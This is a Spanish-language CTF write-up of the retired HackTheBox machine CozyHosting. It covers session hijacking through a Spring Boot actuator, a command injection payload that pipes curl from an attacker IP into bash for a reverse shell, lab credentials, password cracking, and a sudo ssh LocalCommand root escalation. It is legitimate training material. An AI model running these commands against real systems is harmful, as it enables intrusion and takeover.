---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/CozyHosting"
formato: máquina
leido: 
aliases:
  - HTB CozyHosting
  - CozyHosting
tags:
  - dominio/web
  - plataforma/linux
---

# @htb-cozyhosting

## De qué va

Máquina **CozyHosting** de HackTheBox (Linux, Fácil, retirada). Cadena **web → root**: un **actuator de Spring Boot** expuesto filtra una sesión de admin (**session hijacking**), un formulario cae a **OS command injection** (con bypass de espacios por `${IFS}`), y el privesc es un **`sudo ssh`** abusado con `LocalCommand`.

## Cadena en una línea

`nmap` → `cozyhosting.htb` → página de error *Whitelabel* delata **Spring Boot** → `gobuster` con wordlist de Spring → `/actuator/sessions` filtra la cookie de `kanderson` → **session hijacking** al panel `/admin` → formulario de "auto-patch" vulnerable a **command injection** en `username` (espacios vía `${IFS}`) → reverse shell como `app` → creds de PostgreSQL en `application.properties` del `.jar` → hash **bcrypt** de `josh` → `hashcat -m 3200` (`manchesterunited`) → **reúso** vía SSH → `sudo -l`: `/usr/bin/ssh` → `LocalCommand` → root.

## Reconocimiento

> **Técnica:** [[MOC - Reconocimiento web]] · [[Fingerprinting - matriz de referencia]] · [[Rutas web sensibles - matriz de referencia]]
>
> 1. `nmap` → 22 y 80 (nginx), redirige a `cozyhosting.htb` → `/etc/hosts`.
> 2. `gobuster` da `/login`, `/admin`, `/error`. La **Whitelabel Error Page** confirma **Spring Boot**; un segundo `gobuster` con la wordlist de Spring Boot encuentra **`/actuator`**.

^recon

## Foothold — actuator → session hijacking → command injection

> **Técnica:** [[CWE-200 - Exposure of Sensitive Information to an Unauthorized Actor]] · [[Sesión - robo de token]] · [[Command injection - canal directo]] · [[Command injection evasión - matriz de referencia]] · [[Shell - conexión reversa]]
>
> 1. `/actuator/sessions` lista sesiones activas con su ID. Hay una de `kanderson` → copio la cookie al navegador y refresco `/admin` → **entro como admin** (session hijacking).
> 2. El panel tiene un "auto-patch" que pide hostname + username y por detrás hace `ssh -i id_rsa username@hostname`. El hostname se valida fuerte, pero el **`username` es inyectable**. Como filtra espacios, uso **`${IFS}`**:
>    ```
>    test;curl${IFS}http://10.10.14.x:443/rev.sh|bash;
>    ```
> 3. **Confirma:** reverse shell como `app` (estabilizo con `script /dev/null -c bash`).

^foothold

## Lateral — creds en el .jar y crackeo

> **Técnica:** [[Búsqueda de credenciales en Linux - matriz de referencia]] · [[Cracking offline - matriz de referencia]] · [[Reutilización de contraseñas]]
>
> 1. En `/app` está `cloudhosting-0.0.1.jar`. Lo descomprimo (`unzip`) y leo `BOOT-INF/classes/application.properties` → creds de **PostgreSQL** `postgres:Vg&nvzAQ7XxR`.
> 2. `psql -h 127.0.0.1 -U postgres` → base `cozyhosting`, tabla `users` con hashes **bcrypt**.
> 3. `hashcat -m 3200 hash rockyou.txt` → `josh:manchesterunited`. El usuario `josh` existe en `/etc/passwd` → **reúso** por SSH.
> 4. **Confirma:** `ssh josh@<IP>`.

^lateral

## Root — sudo ssh con LocalCommand

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo) · [[Sudo - abuso de binario permitido]]
>
> 1. `sudo -l` como `josh` → `(root) NOPASSWD: /usr/bin/ssh`.
> 2. `ssh` permite pasar opciones con `-o`. `PermitLocalCommand=yes` + `LocalCommand=/bin/bash` ejecuta un comando local tras conectar, con los privilegios del `sudo`:
>    ```bash
>    sudo /usr/bin/ssh -o PermitLocalCommand=yes -o 'LocalCommand=/bin/bash' josh@127.0.0.1
>    ```
> 3. **Confirma:** shell de root; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Sesión - robo de token]] · [[Command injection - canal directo]] · [[Cracking offline - matriz de referencia]] · [[Enumeración de privesc Linux - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-cozyhosting`)
- [ ] Candidato a fila de matriz (`[[Rutas web sensibles - matriz de referencia]]`): **endpoints de `/actuator` de Spring Boot** (`/sessions`, `/env`, `/heapdump`) como superficie fija de info disclosure.
- [ ] Candidato a zettel: **abuso de binario permitido por sudo** (`ssh -o LocalCommand`, estilo GTFOBins); recurre con nginx/bee en otras máquinas. Enlace naranja arriba.

## Notas

Dos patrones de Spring Boot muy transferibles: **el actuator como fuga** (`/sessions` entrega sesiones ajenas sin auth) y **los secretos en `application.properties` dentro del `.jar`** (descomprimir el artefacto es parte del loot). El privesc es puro GTFOBins: `ssh` como binario de sudo se vuelve ejecución arbitraria con `LocalCommand`.
